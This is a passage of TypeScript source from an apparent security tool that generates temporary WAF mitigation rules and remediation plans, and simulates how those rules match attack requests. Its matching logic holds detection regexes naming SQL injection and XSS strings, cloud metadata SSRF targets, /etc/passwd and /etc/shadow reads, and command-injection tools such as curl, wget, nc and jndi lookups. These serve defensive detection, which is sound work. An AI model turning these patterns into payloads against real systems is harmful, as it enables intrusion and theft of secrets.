          4000
        ),
        fix_plan: sanitizeAsciiSingleLine(
          'Inventory affected keys and certificates, migrate to NIST PQC / CNSA 2.0 compliant algorithms or strong modern primitives (AES-256-GCM, SHA-256+, ML-KEM/ML-DSA where supported), and plan key rotation.',
          8000
        ),
        verification_criteria: sanitizeAsciiSingleLine(
          'Confirm cryptographic tests and Panoptes PQC/HNDL scanner report compliant algorithms and key lengths on the affected asset.',
          4000
        ),
        recommended_due_days: dueDays,
        priority,
        waf_cleanup_required: false,
      };

    case 'supply_chain_ci':
      return {
        title: sanitizeAsciiSingleLine(`Harden CI/CD or supply-chain control: ${cleanTitle}`, 300),
        remediation_kind: 'config_hardening',
        root_cause_summary: sanitizeAsciiSingleLine(
          `Build-time, CI workflow, or package-install supply-chain risk detected by ${finding.rule_id} (${cleanLocation}). Edge WAF rules do not inspect CI or build pipelines.`,
          4000
        ),
        fix_plan: sanitizeAsciiSingleLine(
          'Pin GitHub Actions to full 40-character commit SHAs, enforce least-privilege workflow `permissions`, disable untrusted lifecycle/postinstall scripts, and audit lockfile provenance.',
          8000
        ),
        verification_criteria: sanitizeAsciiSingleLine(
          'Confirm CI workflow lint (`zizmor`/`actionlint`) and lockfile checks pass with zero findings on the updated branch.',
          4000
        ),
        recommended_due_days: dueDays,
        priority,
        waf_cleanup_required: false,
      };

    case 'desktop_local_binary':
      return {
        title: sanitizeAsciiSingleLine(
          `Fix desktop/local binary security control: ${cleanTitle}`,
          300
        ),
        remediation_kind: 'code_fix',
        root_cause_summary: sanitizeAsciiSingleLine(
          `Local desktop binary, Electron, or updater security issue detected by ${finding.rule_id} (${cleanLocation}). Server-side WAF rules cannot mitigate workstation-side defects.`,
          4000
        ),
        fix_plan: sanitizeAsciiSingleLine(
          'Fix the local binary/Electron hardening or updater signature verification flaw, rebuild signed/notarized release artifacts, and ship an updated release.',
          8000
        ),
        verification_criteria: sanitizeAsciiSingleLine(
          'Confirm signed release manifest verification and Panoptes desktop/static checks pass clean on the shipped build.',
          4000
        ),
        recommended_due_days: dueDays,
        priority,
        waf_cleanup_required: false,
      };

    case 'dev_test_dependency':
      return {
        title: sanitizeAsciiSingleLine(
          `Upgrade vulnerable dependency${context.package_name ? ` (${context.package_name})` : ''}: ${cleanTitle}`,
          300
        ),
        remediation_kind: 'dependency_upgrade',
        root_cause_summary: sanitizeAsciiSingleLine(
          `Dependency vulnerability detected by ${finding.rule_id}${context.cve_id ? ` (${context.cve_id})` : ''} on ${cleanLocation}. Not suitable for HTTP WAF virtual patching.`,
          4000
        ),
        fix_plan: sanitizeAsciiSingleLine(
          'Upgrade the affected package to a fixed version in the workspace manifest and lockfile, remove unused dev/test packages if obsolete, and verify build/test suites pass.',
          8000
        ),
        verification_criteria: sanitizeAsciiSingleLine(
          'Confirm lockfile/SBOM contains the fixed version and Panoptes dependency scans (`trivy`/`osv-scanner`) report zero matching advisories.',
          4000
        ),
        recommended_due_days: dueDays,
        priority,
        waf_cleanup_required: false,
      };

    case 'internal_iam_host_db':
      return {
        title: sanitizeAsciiSingleLine(`Harden IAM, host, or database posture: ${cleanTitle}`, 300),
        remediation_kind: 'config_hardening',
        root_cause_summary: sanitizeAsciiSingleLine(
          `Infrastructure, IAM, host CIS, Kubernetes, or database security finding detected by ${finding.rule_id} (${cleanLocation}). An HTTP WAF cannot enforce internal posture controls.`,
          4000
        ),
        fix_plan: sanitizeAsciiSingleLine(
          'Apply least-privilege IAM/RBAC, host CIS file permissions, or Postgres RLS and pinned `search_path = pg_catalog` via IaC or forward database migration.',
          8000
        ),
        verification_criteria: sanitizeAsciiSingleLine(
          'Confirm IaC/posture/database contract tests and Panoptes posture scan pass clean on the target environment.',
          4000
        ),
        recommended_due_days: dueDays,
        priority,
        waf_cleanup_required: false,
      };

    default:
      return {
        title: sanitizeAsciiSingleLine(`Remediate finding: ${cleanTitle}`, 300),
        remediation_kind: 'code_fix',
        root_cause_summary: sanitizeAsciiSingleLine(
          `Security finding detected by ${finding.rule_id} (${cleanLocation}) without a safe HTTP WAF mitigation vector. Track and remediate the root cause directly.`,
          4000
        ),
        fix_plan: sanitizeAsciiSingleLine(
          'Inspect the finding evidence, implement the root-cause code or configuration fix, and add automated regression coverage.',
          8000
        ),
        verification_criteria: sanitizeAsciiSingleLine(
          'Confirm regression tests pass and a subsequent Panoptes scan verifies the finding is resolved.',
          4000
        ),
        recommended_due_days: dueDays,
        priority,
        waf_cleanup_required: false,
      };
  }
}

// ---------------------------------------------------------------------------
// Public Entry Point
// ---------------------------------------------------------------------------

export interface SuggestWafMitigationsOptions {
  readonly reservedModSecurityRuleIds?: Set<number> | undefined;
}

/**
 * Generates deterministic, reviewable, audit-first temporary WAF mitigation rules across
 * 7 native WAF providers (Cloudflare, AWS WAFv2, ModSecurity/CRS, NGINX, Google Cloud Armor,
 * Fastly VCL, Envoy/Istio) paired with a mandatory root-cause Remediation Follow-Up blueprint.
 *
 * Non-negotiable invariant: WAF rules are ALWAYS classified as `temporary_mitigation`
 * (`is_remediation: false`, `remediation_required: true`) and never fabricated when
 * `waf_applicable` is `false`.
 */
export function suggestWafMitigations(
  finding: WafFindingInput,
  options?: SuggestWafMitigationsOptions
): WafMitigationSuggestion {
  const reservedModSecIds = options?.reservedModSecurityRuleIds ?? new Set<number>();
  const severity = normalizeSeverity(finding.severity);
  const recommendedTtlDays = recommendedMitigationTtlDaysForSeverity(severity);
  const maxTtlDays = maxMitigationTtlDaysForSeverity(severity);
  const context = extractWafContext(finding);
  const applicability = assessWafApplicability(finding, context);
  const recommendedFollowup = buildRecommendedFollowup(finding, severity, applicability, context);

  if (
    !applicability.waf_applicable ||
    !applicability.attack_class ||
    !applicability.mitigation_kind
  ) {
    return {
      classification: MITIGATION_CLASSIFICATION,
      is_remediation: false,
      remediation_required: true,
      mitigation_disclaimer: MITIGATION_DISCLAIMER,
      waf_applicable: false,
      applicability_reason: applicability.applicability_reason,
      attack_class: null,
      mitigation_kind: null,
      severity,
      recommended_ttl_days: recommendedTtlDays,
      max_ttl_days: maxTtlDays,
      extracted_context: context,
      rules: [],
      recommended_followup: recommendedFollowup,
    };
  }

  const attackClass = applicability.attack_class;
  const mitigationKind = applicability.mitigation_kind;
  const meta = ATTACK_CLASS_METADATA[attackClass];
  const targetScope = buildTargetScope(context);

  const isUnscoped = context.route_path === null && attackClass !== 'sensitive_endpoint_exposure';
  const fpRisk = isUnscoped
    ? bumpFalsePositiveRisk(meta.baseFalsePositiveRisk)
    : meta.baseFalsePositiveRisk;
  const fpNotes = [
    ...meta.falsePositiveNotes,
    ...(isUnscoped
      ? [
          'No concrete HTTP route was extracted from finding evidence; rule is path-generic and should be narrowed to the affected route before enforcement.',
        ]
      : []),
    ...context.caveats,
  ];
  const coverageGaps = [
    ...meta.coverageGaps,
    'Temporary edge mitigation only: does not fix the underlying vulnerability, does not close the finding, and must be retired once root-cause remediation is verified.',
  ];

  const sigSpec = buildAttackSignatureSpec(attackClass, context);

  const rules: WafProviderRule[] = [
    buildCloudflareRule(
      attackClass,
      mitigationKind,
      sigSpec,
      context,
      targetScope,
      fpRisk,
      fpNotes,
      coverageGaps,
      recommendedTtlDays
    ),
    buildAwsWafRule(
      attackClass,
      mitigationKind,
      sigSpec,
      context,
      targetScope,
      fpRisk,
      fpNotes,
      coverageGaps,
      recommendedTtlDays
    ),
    buildModSecurityRule(
      attackClass,
      mitigationKind,
      sigSpec,
      context,
      targetScope,
      finding.rule_id,
      fpRisk,
      fpNotes,
      coverageGaps,
      recommendedTtlDays,
      reservedModSecIds
    ),
    buildNginxRule(
      attackClass,
      mitigationKind,
      sigSpec,
      context,
      targetScope,
      fpRisk,
      fpNotes,
      coverageGaps,
      recommendedTtlDays
    ),
    buildCloudArmorRule(
      attackClass,
      mitigationKind,
      sigSpec,
      context,
      targetScope,
      fpRisk,
      fpNotes,
      coverageGaps,
      recommendedTtlDays
    ),
    buildFastlyRule(
      attackClass,
      mitigationKind,
      sigSpec,
      context,
      targetScope,
      fpRisk,
      fpNotes,
      coverageGaps,
      recommendedTtlDays
    ),
    buildEnvoyRule(
      attackClass,
      mitigationKind,
      sigSpec,
      context,
      targetScope,
      fpRisk,
      fpNotes,
      coverageGaps,
      recommendedTtlDays
    ),
  ];

  // Sanity guarantee: all 7 native providers are emitted in canonical order.
  if (rules.length !== NATIVE_WAF_PROVIDERS.length) {
    throw new Error(`Expected all ${NATIVE_WAF_PROVIDERS.length} native WAF provider outputs.`);
  }

  return {
    classification: MITIGATION_CLASSIFICATION,
    is_remediation: false,
    remediation_required: true,
    mitigation_disclaimer: MITIGATION_DISCLAIMER,
    waf_applicable: true,
    applicability_reason: applicability.applicability_reason,
    attack_class: attackClass,
    mitigation_kind: mitigationKind,
    severity,
    recommended_ttl_days: recommendedTtlDays,
    max_ttl_days: maxTtlDays,
    extracted_context: context,
    rules,
    recommended_followup: recommendedFollowup,
  };
}

// ---------------------------------------------------------------------------
// Deterministic WAF Rule Dry-Run & Bypass Simulator (`simulateWafRule`)
// ---------------------------------------------------------------------------

export const wafSimulationBenignResultSchema = z.strictObject({
  id: z.string().min(1),
  label: z.string().min(1),
  method: z.enum(WAF_HTTP_METHODS),
  path: z.string().min(1),
  query: z.string(),
  matched_by_rule: z.boolean(),
  note: z.string().min(1),
});
export type WafSimulationBenignResult = z.output<typeof wafSimulationBenignResultSchema>;

export const wafSimulationAttackResultSchema = z.strictObject({
  id: z.string().min(1),
  label: z.string().min(1),
  evasion_technique: z.string().min(1),
  method: z.enum(WAF_HTTP_METHODS),
  path: z.string().min(1),
  query: z.string(),
  detected: z.boolean(),
  note: z.string().min(1),
});
export type WafSimulationAttackResult = z.output<typeof wafSimulationAttackResultSchema>;

export const wafBypassRiskSchema = z.strictObject({
  id: z.string().min(1),
  technique: z.string().min(1),
  severity: z.enum(SEVERITIES),
  summary: z.string().min(1),
  hardening_recommendation: z.string().min(1),
});
export type WafBypassRisk = z.output<typeof wafBypassRiskSchema>;

export const wafProviderBudgetSchema = z.strictObject({
  provider: nativeWafProviderSchema,
  metric_name: z.string().min(1),
  unit: z.string().min(1),
  estimated_usage: z.number().nonnegative(),
  limit: z.number().positive(),
  utilization_pct: z.number().min(0),
  within_limit: z.boolean(),
  near_limit_warning: z.string().nullable(),
  details: z.record(z.string(), z.union([z.string(), z.number(), z.boolean()])),
});
export type WafProviderBudget = z.output<typeof wafProviderBudgetSchema>;

export const wafRuleSimulationResultSchema = z.strictObject({
  classification: z.literal(MITIGATION_CLASSIFICATION),
  is_remediation: z.literal(false),
  remediation_required: z.literal(true),
  mitigation_disclaimer: z.string().min(1),
  waf_applicable: z.boolean(),
  provider: nativeWafProviderSchema,
  attack_class: wafAttackClassSchema.nullable(),
  rule_name: z.string().nullable(),
  target_scope: z.string().nullable(),
  benign_total: z.int().nonnegative(),
  benign_false_positives: z.int().nonnegative(),
  benign_false_positive_rate_pct: z.number().min(0).max(100),
  benign_test_results: z.array(wafSimulationBenignResultSchema),
  attack_total: z.int().nonnegative(),
  attack_detected_count: z.int().nonnegative(),
  attack_coverage_pct: z.number().min(0).max(100),
  attack_test_results: z.array(wafSimulationAttackResultSchema),
  bypass_risks: z.array(wafBypassRiskSchema),
  provider_budget: wafProviderBudgetSchema.nullable(),
  summary: z.string().min(1),
});
export type WafRuleSimulationResult = z.output<typeof wafRuleSimulationResultSchema>;

interface SimulatedHttpRequest {
  readonly id: string;
  readonly label: string;
  readonly evasion_technique?: string | undefined;
  readonly method: WafHttpMethod;
  readonly host: string;
  readonly path: string;
  readonly query: string;
  readonly headers: Readonly<Record<string, string>>;
  readonly body: string;
  readonly simulatedBurstPerMin?: number | undefined;
  readonly bypassMeta?:
    | {
        readonly id: string;
        readonly technique: string;
        readonly severity: Severity;
        readonly summary: string;
        readonly hardening_recommendation: string;
      }
    | undefined;
}

const SIM_SEVERITY_RANK: Readonly<Record<Severity, number>> = Object.freeze({
  critical: 4,
  high: 3,
  medium: 2,
  low: 1,
  info: 0,
});

function isWafMitigationSuggestion(
  input: WafMitigationSuggestion | WafFindingInput
): input is WafMitigationSuggestion {
  return (
    typeof input === 'object' &&
    input !== null &&
    'waf_applicable' in input &&
    'extracted_context' in input &&
    'rules' in input &&
    'classification' in input
  );
}

/** Single-pass percent-only URL decoder (preserves literal '+' in URI paths and JSON bodies). */
function safePercentOnlyDecode(raw: string): string {
  return raw.replace(/%([0-9A-Fa-f]{2})/g, (_match, hex: string) => {
    const code = Number.parseInt(hex, 16);
    if (!Number.isFinite(code)) return _match;
    return String.fromCharCode(code);
  });
}

/** Single-pass query/form URL decoder: converts '+' to space before '%XX' percent decoding. */
function safeQueryUrlDecode(raw: string): string {
  return safePercentOnlyDecode(raw.replaceAll('+', ' '));
}

function normalizeDotSegments(path: string): string {
  const rawParts = path.split('/');
  const out: string[] = [];
  for (const part of rawParts) {
    if (part === '' || part === '.') continue;
    if (part === '..') {
      out.pop();
      continue;
    }
    out.push(part);
  }
  return `/${out.join('/')}`;
}

function insertDotSegment(routePath: string): string {
  const parts = routePath.split('/').filter((p) => p.length > 0);
  if (parts.length === 0) return '/./';
  if (parts.length === 1) return `/./${parts[0]}`;
  return `/${parts.slice(0, -1).join('/')}/./${parts[parts.length - 1]}`;
}

function getHeaderLower(headers: Readonly<Record<string, string>>, name: string): string {
  const target = name.toLowerCase();
  for (const [key, val] of Object.entries(headers)) {
    if (key.toLowerCase() === target) return val;
  }
  return '';
}

function hasHeader(headers: Readonly<Record<string, string>>, name: string): boolean {
  return getHeaderLower(headers, name).length > 0;
}

interface ProviderCapabilities {
  readonly inspectsBody: boolean;
  readonly singleUrlDecodesQuery: boolean;
  readonly singleUrlDecodesPath: boolean;
  readonly decodesBodyUrl: 'none' | 'percent' | 'query';
  readonly normalizesDotSegments: boolean;
}

function getProviderCapabilities(
  provider: NativeWafProvider,
  attackClass: WafAttackClass
): ProviderCapabilities {
  switch (provider) {
    case 'cloudflare':
      return {
        inspectsBody: true,
        singleUrlDecodesQuery: false,
        singleUrlDecodesPath: false,
        decodesBodyUrl: 'none',
        normalizesDotSegments: false,
      };
    case 'aws_waf':
      return {
        inspectsBody: true,
        singleUrlDecodesQuery: true,
        singleUrlDecodesPath: true,
        decodesBodyUrl:
          attackClass === 'xxe_xml_injection' || attackClass === 'graphql_abuse' ? 'none' : 'query',
        normalizesDotSegments: false,
      };
    case 'modsecurity':
      return {
        inspectsBody: true,
        singleUrlDecodesQuery: true,
        singleUrlDecodesPath: true,
        decodesBodyUrl: 'query',
        normalizesDotSegments: attackClass === 'sensitive_endpoint_exposure',
      };
    case 'nginx':
      return {
        inspectsBody: false,
        singleUrlDecodesQuery: false,
        singleUrlDecodesPath: true,
        decodesBodyUrl: 'none',
        normalizesDotSegments: true,
      };
    case 'cloud_armor': {
      const usesPreconfiguredWaf =
        attackClass === 'sql_injection' ||
        attackClass === 'cross_site_scripting' ||
        attackClass === 'path_traversal' ||
        attackClass === 'command_injection_rce' ||
        attackClass === 'xxe_xml_injection';
      return {
        inspectsBody: usesPreconfiguredWaf,
        singleUrlDecodesQuery: usesPreconfiguredWaf,
        singleUrlDecodesPath: usesPreconfiguredWaf,
        decodesBodyUrl: usesPreconfiguredWaf ? 'query' : 'none',
        normalizesDotSegments: false,
      };
    }
    case 'fastly':
      return {
        inspectsBody: false,
        singleUrlDecodesQuery: true,
        singleUrlDecodesPath: false,
        decodesBodyUrl: 'none',
        normalizesDotSegments: false,
      };
    case 'envoy':
      return {
        inspectsBody:
          attackClass === 'sql_injection' ||
          attackClass === 'cross_site_scripting' ||
          attackClass === 'ssrf' ||
          attackClass === 'command_injection_rce' ||
          attackClass === 'xxe_xml_injection' ||
          attackClass === 'graphql_abuse' ||
          attackClass === 'deserialization_prototype_pollution',
        singleUrlDecodesQuery: true,
        singleUrlDecodesPath: true,
        decodesBodyUrl: 'percent',
        normalizesDotSegments: false,
      };
  }
}

function matchesSimulatedRequest(
  attackClass: WafAttackClass,
  context: WafExtractedContext,
  provider: NativeWafProvider,
  req: SimulatedHttpRequest
): { readonly matched: boolean; readonly reason: string } {
  const caps = getProviderCapabilities(provider, attackClass);

  // 1. Scope checks: hostname, HTTP method, route prefix.
  if (context.hostname && req.host.toLowerCase() !== context.hostname.toLowerCase()) {
    return {
      matched: false,
      reason: `Host '${req.host}' outside scoped host '${context.hostname}'.`,
    };
  }
  if (context.http_method && req.method.toUpperCase() !== context.http_method.toUpperCase()) {
    return {
      matched: false,
      reason: `Method ${req.method} bypassed method-scoped rule (${context.http_method}).`,
    };
  }

  const effectivePathRaw = caps.singleUrlDecodesPath ? safePercentOnlyDecode(req.path) : req.path;
  const effectivePath = caps.normalizesDotSegments
    ? normalizeDotSegments(effectivePathRaw)
    : effectivePathRaw;
  const pathLower = effectivePath.toLowerCase();

  if (context.route_path && attackClass !== 'sensitive_endpoint_exposure') {
    const scopeRouteLower = context.route_path.toLowerCase();
    if (!pathLower.startsWith(scopeRouteLower)) {
      return {
        matched: false,
        reason: `Path '${req.path}' did not match scoped route prefix '${context.route_path}'.`,
      };
    }
  }

  const queryForMatch = (
    caps.singleUrlDecodesQuery ? safeQueryUrlDecode(req.query) : req.query
  ).toLowerCase();
  const reqContentTypeLower = getHeaderLower(req.headers, 'content-type').toLowerCase();
  const bodyForMatch = !caps.inspectsBody
    ? ''
    : caps.decodesBodyUrl === 'query' ||
        (caps.decodesBodyUrl === 'percent' &&
          reqContentTypeLower.includes('application/x-www-form-urlencoded'))
      ? safeQueryUrlDecode(req.body).toLowerCase()
      : caps.decodesBodyUrl === 'percent'
        ? safePercentOnlyDecode(req.body).toLowerCase()
        : req.body.toLowerCase();
  const combinedQueryAndBody = `${queryForMatch}\n${bodyForMatch}`;
  const fullUri = `${pathLower}${queryForMatch ? `?${queryForMatch}` : ''}`;

  // Parameter scoping check for query-scoped classes when body is empty or not inspected.
  const paramName = context.parameter_name?.toLowerCase() ?? null;
  const hasScopedParamInQuery =
    paramName === null || req.query.toLowerCase().includes(`${paramName}=`);

  switch (attackClass) {
    case 'sql_injection': {
      const hasSelectFromClause = (input: string, allowEncodedSpaces: boolean): boolean => {
        const lower = input.toLowerCase();
        const isSpace = (ch: string): boolean =>
          ch === ' ' || ch === '\t' || ch === '\r' || ch === '\n' || ch === '\f' || ch === '\v';
        const skipSeps = (pos: number): number => {
          let i = pos;
          while (i < lower.length) {
            const ch = lower.charAt(i);
            if (isSpace(ch) || (allowEncodedSpaces && ch === '+')) {
              i += 1;
            } else if (allowEncodedSpaces && lower.startsWith('%20', i)) {
              i += 3;
            } else {
              break;
            }
          }
          return i;
        };
        let searchFrom = 0;
        while (searchFrom < lower.length) {
          const idx = lower.indexOf('select', searchFrom);
          if (idx === -1) return false;
          const afterSelect = idx + 6;
          const afterFirstSep = skipSeps(afterSelect);
          if (afterFirstSep > afterSelect) {
            const maxProjEnd = Math.min(lower.length, afterFirstSep + 40);
            for (let mid = afterFirstSep + 1; mid <= maxProjEnd; mid += 1) {
              const afterSecondSep = skipSeps(mid);
              if (afterSecondSep > mid && lower.startsWith('from', afterSecondSep)) {
                return true;
              }
            }
          }
          searchFrom = afterSelect;
        }
        return false;
      };
      const sqliRe =
        provider === 'nginx'
          ? /(?:union(?:\+|%20)+select|pg_sleep|sleep\(|waitfor(?:\+|%20)+delay|or(?:\+|%20)+1=1)/i
          : provider === 'cloudflare'
            ? /(?:union(?:\s|\+|%20)+all(?:\s|\+|%20)+select|union(?:\s|\+|%20)+select|sleep\s*\(|benchmark\s*\(|pg_sleep\s*\(|waitfor(?:\s|\+|%20)+delay|or(?:\s|\+|%20)+1=1|'\s*or\s*'1'='1)/i
            : /(?:union\s+all\s+select|union\s+select|sleep\s*\(|benchmark\s*\(|pg_sleep\s*\(|waitfor\s+delay|or\s+1=1|'\s*or\s*'1'='1)/i;
      const paramGateOk =
        paramName === null ||
        provider === 'aws_waf' ||
        provider === 'cloud_armor' ||
        provider === 'nginx' ||
        hasScopedParamInQuery ||
        (caps.inspectsBody && bodyForMatch.length > 0 && provider === 'envoy');
      if (!paramGateOk) {
        return {
          matched: false,
          reason: `Payload omitted scoped query parameter '${paramName}' on ${provider}.`,
        };
      }
      if (
        sqliRe.test(combinedQueryAndBody) ||
        (provider !== 'nginx' &&
          hasSelectFromClause(combinedQueryAndBody, provider === 'cloudflare'))
      ) {
        return { matched: true, reason: `Matched SQL injection signature on ${provider}.` };
      }
      return {
        matched: false,
        reason:
          !caps.inspectsBody && req.body.length > 0
            ? `${provider} rule does not inspect HTTP request bodies.`
            : `No SQL injection signature matched in ${provider} inspected fields.`,
      };
    }

    case 'cross_site_scripting': {
      const xssRe =
        provider === 'nginx' || provider === 'cloudflare'
          ? /(?:<\s*script\b|%3c\s*script\b|javascript\s*:|on(?:error|load|mouseover|focus|click)\s*=|<\s*iframe\b|<\s*svg\b)/i
          : /(?:<\s*script\b|javascript\s*:|on(?:error|load|mouseover|focus|click)\s*=|<\s*iframe\b|<\s*svg\b)/i;
      const paramGateOk =
        paramName === null ||
        provider === 'aws_waf' ||
        provider === 'cloud_armor' ||
        provider === 'nginx' ||
        hasScopedParamInQuery ||
        (caps.inspectsBody && bodyForMatch.length > 0 && provider === 'envoy');
      if (!paramGateOk) {
        return {
          matched: false,
          reason: `Payload omitted scoped query parameter '${paramName}' on ${provider}.`,
        };
      }
      if (xssRe.test(combinedQueryAndBody)) {
        return { matched: true, reason: `Matched XSS signature on ${provider}.` };
      }
      return {
        matched: false,
        reason:
          !caps.inspectsBody && req.body.length > 0
            ? `${provider} rule does not inspect HTTP request bodies.`
            : `No XSS signature matched in ${provider} inspected fields.`,
      };
    }

    case 'ssrf': {
      const ssrfRe =
        /(?:169\.254\.169\.254|169\.254\.170\.2|metadata\.google\.internal|metadata\.goog|fd00:ec2::254|127\.0\.0\.1|localhost|0\.0\.0\.0|\[::1\]|file:\/\/|gopher:\/\/|dict:\/\/)/i;
      const paramGateOk =
        paramName === null ||
        provider === 'aws_waf' ||
        provider === 'cloud_armor' ||
        provider === 'nginx' ||
        hasScopedParamInQuery ||
        (caps.inspectsBody && bodyForMatch.length > 0 && provider === 'envoy');
      if (!paramGateOk) {
        return {
          matched: false,
          reason: `Payload omitted scoped query parameter '${paramName}' on ${provider}.`,
        };
      }
      if (ssrfRe.test(combinedQueryAndBody) || ssrfRe.test(pathLower)) {
        return {
          matched: true,
          reason: `Matched SSRF metadata/internal target signature on ${provider}.`,
        };
      }
      return {
        matched: false,
        reason:
          !caps.inspectsBody && req.body.length > 0
            ? `${provider} rule does not inspect HTTP request bodies.`
            : `No SSRF signature matched in ${provider} inspected fields.`,
      };
    }

    case 'path_traversal': {
      const travRe = /(?:\.\.\/|\.\.\\|%2e%2e|\/etc\/passwd|\/etc\/shadow|\/proc\/self\/)/i;
      const rawUri = `${req.path.toLowerCase()}${req.query ? `?${req.query.toLowerCase()}` : ''}`;
      const matched = travRe.test(fullUri) || travRe.test(rawUri);
      return matched
        ? { matched: true, reason: `Matched path traversal / LFI marker on ${provider}.` }
        : { matched: false, reason: `No path traversal marker matched on ${provider}.` };
    }

    case 'command_injection_rce': {
      const rceRe =
        /(?:\$\{jndi:(?:ldap|ldaps|rmi|dns|iiop|http):|class\.module\.classloader|\$\(|;[\s+]*(?:cat|id|whoami|uname|curl|wget|sh|bash|nc|python|perl)\b|\|[\s+]*(?:sh|bash|id|whoami|cat)\b|\{\{[^\r\n]{0,200}\}\})/i;
      const inspectsUa =
        provider === 'cloudflare' ||
        provider === 'cloud_armor' ||
        provider === 'fastly' ||
        provider === 'envoy' ||
        provider === 'modsecurity';
      const uaLower = inspectsUa ? getHeaderLower(req.headers, 'user-agent').toLowerCase() : '';
      if (rceRe.test(fullUri) || rceRe.test(bodyForMatch) || uaLower.includes('${jndi:')) {
        return {
          matched: true,
          reason: `Matched command/expression injection marker on ${provider}.`,
        };
      }
      return {
        matched: false,
        reason:
          !caps.inspectsBody && req.body.length > 0
            ? `${provider} rule does not inspect HTTP request bodies.`
            : `No command/RCE signature matched on ${provider}.`,
      };
    }

    case 'xxe_xml_injection': {
      const xxeRe = /<!(?:doctype|entity)\b/i;
      const ctLower = getHeaderLower(req.headers, 'content-type').toLowerCase();
      if (provider === 'nginx') {
        return ctLower.includes('application/xml') || ctLower.includes('text/xml')
          ? {
              matched: true,
              reason:
                'nginx matched XML Content-Type header guard (cannot inspect XML body entities).',
            }
          : {
              matched: false,
              reason: 'nginx XML Content-Type header guard did not match request.',
            };
      }
      if (provider === 'fastly') {
        if (ctLower.includes('application/xml') || ctLower.includes('text/xml')) {
          return {
            matched: true,
            reason:
              'fastly matched XML Content-Type header guard (cannot inspect XML body entities).',
          };
        }
        return xxeRe.test(queryForMatch)
          ? { matched: true, reason: 'Matched XXE DOCTYPE/ENTITY marker in query on fastly.' }
          : {
              matched: false,
              reason:
                'fastly rule does not inspect XML request bodies and no query marker matched.',
            };
      }
      if (provider === 'aws_waf' || provider === 'cloudflare' || provider === 'modsecurity') {
        return xxeRe.test(bodyForMatch)
          ? { matched: true, reason: `Matched XXE DOCTYPE/ENTITY marker in body on ${provider}.` }
          : {
              matched: false,
              reason: `${provider} XXE rule inspects request body only; no body DOCTYPE/ENTITY marker matched.`,
            };
      }
      if (xxeRe.test(bodyForMatch) || xxeRe.test(queryForMatch)) {
        return { matched: true, reason: `Matched XXE DOCTYPE/ENTITY marker on ${provider}.` };
      }
      return {
        matched: false,
        reason: !caps.inspectsBody
          ? `${provider} rule does not inspect XML request bodies.`
          : `No XXE marker matched on ${provider}.`,
      };
    }

    case 'auth_bypass_missing_auth': {
      const spoofHeader = (context.header_name ?? 'x-original-url').toLowerCase();
      const hasSpoof =
        hasHeader(req.headers, spoofHeader) || hasHeader(req.headers, 'x-rewrite-url');
      const missingAuth =
        !hasHeader(req.headers, 'authorization') && !hasHeader(req.headers, 'cookie');
      const checksMissingAuth =
        provider === 'cloudflare' ||
        provider === 'cloud_armor' ||
        provider === 'fastly' ||
        provider === 'envoy';
      if (hasSpoof || (checksMissingAuth && missingAuth)) {
        return {
          matched: true,
          reason: hasSpoof
            ? `Blocked spoofed proxy rewrite header on ${provider}.`
            : `Blocked unauthenticated request missing Authorization and Cookie headers on ${provider}.`,
        };
      }
      return {
        matched: false,
        reason: `Request did not trigger auth-bypass header guard on ${provider}.`,
      };
    }

    case 'credential_stuffing_rate_abuse': {
      const targetRoute = (context.route_path ?? '/login').toLowerCase();
      if (!pathLower.startsWith(targetRoute)) {
        return {
          matched: false,
          reason: `Path '${req.path}' outside rate-limited route '${targetRoute}'.`,
        };
      }
      const burst = req.simulatedBurstPerMin ?? 1;
      if (burst > 20) {
        return {
          matched: true,
          reason: `Simulated burst (${burst} req/min) exceeded 20 req/min per-IP rate threshold on ${provider}.`,
        };
      }
      return {
        matched: false,
        reason: `Simulated rate (${burst} req/min) remained below per-IP rate-limit threshold.`,
      };
    }

    case 'open_redirect': {
      const targetParam = (context.parameter_name ?? 'redirect').toLowerCase();
      const escapedParam = escapeRegexLiteral(targetParam);
      const redirRe = !caps.singleUrlDecodesQuery
        ? new RegExp(
            `(?:^|&)(?:${escapedParam}|redirect|next|return_to|url|callback)=(?:https?:|https?%3a|\\/\\/|%2f%2f|\\\\\\\\)`,
            'i'
          )
        : new RegExp(
            `(?:^|&)(?:${escapedParam}|redirect|next|return_to|url|callback)=(?:https?:\\/\\/|https?:|\\/\\/|\\\\\\\\)`,
            'i'
          );
      if (redirRe.test(queryForMatch)) {
        return {
          matched: true,
          reason: `Matched external-scheme open redirect parameter on ${provider}.`,
        };
      }
      return {
        matched: false,
        reason: `No external redirect parameter matched in ${provider} inspected query.`,
      };
    }

    case 'graphql_abuse': {
      const gqlRe = /(?:__schema|__type\b|introspectionquery)/i;
      const bodyOversize =
        (provider === 'cloudflare' || provider === 'envoy') && req.body.length > 32_768;
      if (gqlRe.test(queryForMatch) || gqlRe.test(bodyForMatch) || bodyOversize) {
        return {
          matched: true,
          reason: `Matched GraphQL introspection or size guard on ${provider}.`,
        };
      }
      return {
        matched: false,
        reason:
          !caps.inspectsBody && req.body.length > 0
            ? `${provider} rule does not inspect GraphQL POST bodies.`
            : `No GraphQL introspection marker matched on ${provider}.`,
      };
    }

    case 'sensitive_endpoint_exposure': {
      const sensPrefixRe =
        /^\/(?:\.env|\.git|actuator|swagger|api-docs|debug|metrics|pprof|phpinfo)/i;
      const sensSuffixRe = /\.(?:bak|sql|dump|old|orig|swp|tar\.gz)$/i;
      const matched = context.route_path
        ? pathLower.startsWith(context.route_path.toLowerCase())
        : sensPrefixRe.test(pathLower) || sensSuffixRe.test(pathLower);
      return matched
        ? { matched: true, reason: `Matched exposed sensitive endpoint path on ${provider}.` }
        : {
            matched: false,
            reason: `Path '${req.path}' did not match sensitive endpoint guard on ${provider}.`,
          };
    }

    case 'deserialization_prototype_pollution': {
      const deserRe =
        /(?:__proto__|constructor(?:\s{0,8}\[\s{0,8}|\s{0,8}\.\s{0,8}|)["']?prototype|prototype\s{0,8}\[|ro0ab|aced0005)/i;
      if (deserRe.test(queryForMatch) || deserRe.test(bodyForMatch) || deserRe.test(pathLower)) {
        return {
          matched: true,
          reason: `Matched prototype-pollution / deserialization marker on ${provider}.`,
        };
      }
      return {
        matched: false,
        reason:
          !caps.inspectsBody && req.body.length > 0
            ? `${provider} rule does not inspect JSON/serialized POST bodies.`
            : `No deserialization or prototype-pollution marker matched on ${provider}.`,
      };
    }

    case 'crlf_header_smuggling': {
      const rawUri = `${req.path.toLowerCase()}${req.query ? `?${req.query.toLowerCase()}` : ''}`;
      const hasCrlf = /%0d|%0a|\r|\n/i.test(rawUri);
      const hasClTeConflict =
        provider !== 'nginx' &&
        provider !== 'modsecurity' &&
